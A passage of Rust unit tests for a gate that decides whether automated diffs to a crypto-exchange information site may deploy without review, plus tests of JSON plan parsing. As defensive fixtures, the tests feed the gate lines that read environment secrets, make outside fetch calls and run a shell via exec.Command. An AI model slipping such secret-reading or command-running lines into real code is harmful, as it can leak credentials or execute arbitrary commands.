        let lines = |n: usize| (0..n).map(|i| format!("+  const a{i} = {i};\n")).collect::<String>();
        let lib = |n: usize| format!("diff --git a/src/lib/types.ts b/src/lib/types.ts\n--- a/src/lib/types.ts\n+++ b/src/lib/types.ts\n@@ -1 +1 @@\n{}", lines(n));
        assert!(managed_verdict(&lib(10), true, 0, "review", &[]).iter().any(|r| r.contains("留给你确认")));
        assert!(managed_verdict(&lib(10), true, 0, "small", &[]).is_empty(), "{:?}", managed_verdict(&lib(10), true, 0, "small", &[]));
        assert!(managed_verdict(&lib(100), true, 0, "small", &[]).iter().any(|r| r.contains("小改动")));
        assert!(managed_verdict(&lib(100), true, 0, "all", &[]).is_empty());
        // 任何一档都拦：依赖 / 配置、服务端、读环境变量、外部请求、新的外部包
        for (path, line) in [("package.json", "+  \"x\": \"1\""), ("astro.config.mjs", "+  site: 'x',"), ("src/pages/api/hook.ts", "+export const a = 1;"), ("src/lib/a.ts", "+const k = process.env.KEY;"), ("src/components/A.astro", "+const r = await fetch('https://x.com');"), ("src/lib/a.ts", "+import lodash from 'lodash';")] {
            let d = format!("diff --git a/{path} b/{path}\n--- a/{path}\n+++ b/{path}\n@@ -1 +1 @@\n{line}\n");
            assert!(!managed_verdict(&d, true, 0, "all", &[]).is_empty(), "{path} {line}");
        }
        // 本地文件的导入、样式文件，小改动可以自动上线
        let ok = "diff --git a/src/components/A.astro b/src/components/A.astro\n--- a/src/components/A.astro\n+++ b/src/components/A.astro\n@@ -1 +1 @@\n+import Links from './Links.astro';\n+<Links items={block.links} />\ndiff --git a/src/styles/a.css b/src/styles/a.css\n--- a/src/styles/a.css\n+++ b/src/styles/a.css\n@@ -1 +1 @@\n+.links { margin: 0; }\n";
        assert!(managed_verdict(ok, true, 0, "small", &[]).is_empty(), "{:?}", managed_verdict(ok, true, 0, "small", &[]));
    }

    #[test]
    fn site_listed_code_files_follow_the_plan_setting() {
        let go = "diff --git a/internal/site/build.go b/internal/site/build.go\n--- a/internal/site/build.go\n+++ b/internal/site/build.go\n@@ -1 +1 @@\n-\tTitle: \"MEXC fees\",\n+\tTitle: \"MEXC fees 2026: maker, taker and withdrawal\",\n";
        let list = vec!["internal/site/build.go".to_string()];
        assert!(managed_verdict(go, true, 0, "small", &[]).iter().any(|r| r.contains("服务端代码不自动改")));
        assert!(managed_verdict(go, true, 0, "small", &list).is_empty(), "{:?}", managed_verdict(go, true, 0, "small", &list));
        assert!(managed_verdict(go, true, 0, "review", &list).iter().any(|r| r.contains("改了代码")));
        // 目录也行
        assert!(managed_verdict(go, true, 0, "all", &["internal/site/".to_string()]).is_empty());
        // 放行的文件里照样查危险写法
        let env = go.replace("+\tTitle", "+\tk := os.Getenv(\"KEY\")\n+\tTitle");
        assert!(managed_verdict(&env, true, 0, "all", &list).iter().any(|r| r.contains("读环境变量")));
        // 依赖、配置、脚本永远不放行
        for p in ["go.mod", "package.json", ".github/workflows/x.yml", "scripts/deploy.sh", "wrangler.toml", "migrations/1.sql"] {
            assert!(never_allow(p), "{p}");
            let d = format!("diff --git a/{p} b/{p}\n--- a/{p}\n+++ b/{p}\n@@ -1 +1 @@\n+x\n");
            assert!(!managed_verdict(&d, true, 0, "all", &[p.to_string()]).is_empty(), "{p}");
        }
        assert!(!never_allow("internal/site/build.go") && !never_allow("cmd/site/main.go") && !never_allow("server/pages.py"));
    }

    #[test]
    fn backend_templates_and_tests_are_not_server_code() {
        let file = |p: &str, line: &str| format!("diff --git a/{p} b/{p}\n--- a/{p}\n+++ b/{p}\n@@ -1 +1 @@\n-old\n+{line}\n");
        // Go 站的页面模板按页面内容判断，不用放行
        let tmpl = file("internal/web/templates/hant/learn_hk_vatp.html", "<h1>香港證監會持牌虛擬資產交易平台名單</h1>");
        assert!(managed_verdict(&tmpl, true, 0, "review", &[]).is_empty(), "{:?}", managed_verdict(&tmpl, true, 0, "review", &[]));
        assert!(managed_verdict(&file("internal/web/templates/a.gohtml", "<p>x</p>"), true, 0, "review", &[]).is_empty());
        // 测试文件按方案的代码改动设置判断，危险写法照样拦
        let test = file("internal/web/hant_test.go", "\twant := \"香港證監會持牌虛擬資產交易平台名單\"");
        assert!(managed_verdict(&test, true, 0, "all", &[]).is_empty(), "{:?}", managed_verdict(&test, true, 0, "all", &[]));
        assert!(managed_verdict(&test, true, 0, "review", &[]).iter().any(|r| r.contains("改了代码")));
        assert!(managed_verdict(&file("internal/web/hant_test.go", "\tout, _ := exec.Command(\"sh\").Output()"), true, 0, "all", &[]).iter().any(|r| r.contains("执行命令")));
        assert!(managed_verdict(&file("server/tests/test_pages.py", "    assert title == 'x'"), true, 0, "all", &[]).is_empty());
        // 后端目录里的正文
        assert!(managed_verdict(&file("internal/web/guides/launchpool.en.md", "# Binance Launchpool"), true, 0, "review", &[]).is_empty());
        // 普通 Go 代码：「代码改动：全部」时按代码判断（危险写法照样拦），其他设置要放进站点清单
        let go = file("internal/web/hant_only.go", "\t\"title\": \"香港持牌交易所名單\",");
        assert!(managed_verdict(&go, true, 0, "all", &[]).is_empty(), "{:?}", managed_verdict(&go, true, 0, "all", &[]));
        assert!(managed_verdict(&go, true, 0, "small", &[]).iter().any(|r| r.contains("服务端代码不自动改")));
        assert!(managed_verdict(&file("internal/site/build.go", "\tk := os.Getenv(\"KEY\")"), true, 0, "all", &[]).iter().any(|r| r.contains("读环境变量")));
        // 脚本 / 部署 / CI 目录、Worker / Functions / API 路由，「全部」也拦
        for p in ["scripts/deploy_test.go", "deploy/index.html", "functions/api/page.html", ".github/x.html", "functions/x.ts", "src/pages/api/rates.ts", "go.mod"] {
            assert!(managed_verdict(&file(p, "x"), true, 0, "all", &[]).iter().any(|r| r.contains("服务端代码不自动改")), "{p}");
        }
    }

    #[test]
    fn plan_tasks_carry_the_expected_effect() {
        let r = "```json\n{\"notes\":\"\",\"positioning\":\"x\",\"tasks\":[{\"title\":\"改 /zh/fees/ 标题\",\"page\":\"https://x.com/zh/fees/\",\"change\":\"meta\",\"why\":\"点击率低\",\"priority\":1,\"expect\":{\"metric\":\"ctr\",\"query\":\"gate 手续费\",\"note\":\"点击率从 2.2% 提到 3% 以上\"}},{\"title\":\"补内容\",\"change\":\"content\",\"priority\":2}]}\n```";
        let (_, t) = parse_plan_full(r).unwrap();
        assert_eq!(t[0].expect, Expect { metric: "ctr".into(), query: "gate 手续费".into(), note: "点击率从 2.2% 提到 3% 以上".into() });
        assert_eq!(t[1].expect, Expect::default());
        assert_eq!(default_metric_for("meta"), "ctr");
        assert_eq!(default_metric_for("new_content"), "impressions");
    }

    #[test]
    fn plans_parse_from_fenced_or_bare_json() {
        let r = "本周计划如下：\n```json\n[{\"title\":\"改 /zh/ 标题\",\"page\":\"https://x.com/zh/\",\"change\":\"meta\",\"why\":\"点击率低\",\"priority\":1},{\"title\":\"\",\"change\":\"meta\"},{\"title\":\"写一篇费率对比\",\"change\":\"weird\"}]\n```\n";
        let t = parse_plan(r).unwrap();
        assert_eq!(t.len(), 2);
        assert_eq!(t[0].change, "meta");
        assert_eq!(t[1].change, "content");
        assert_eq!(parse_plan("结论 [{\"title\":\"a\"}] 完").unwrap().len(), 1);
        let (_, t, dropped) = parse_plan_counted("```json\n{\"tasks\":[{\"title\":\"a\"},{\"title\":\"\"},{\"title\":3},\"x\"]}\n```").unwrap();
        assert_eq!((t.len(), dropped), (1, 3));
        assert!(parse_plan("没有计划").is_err());
    }
}
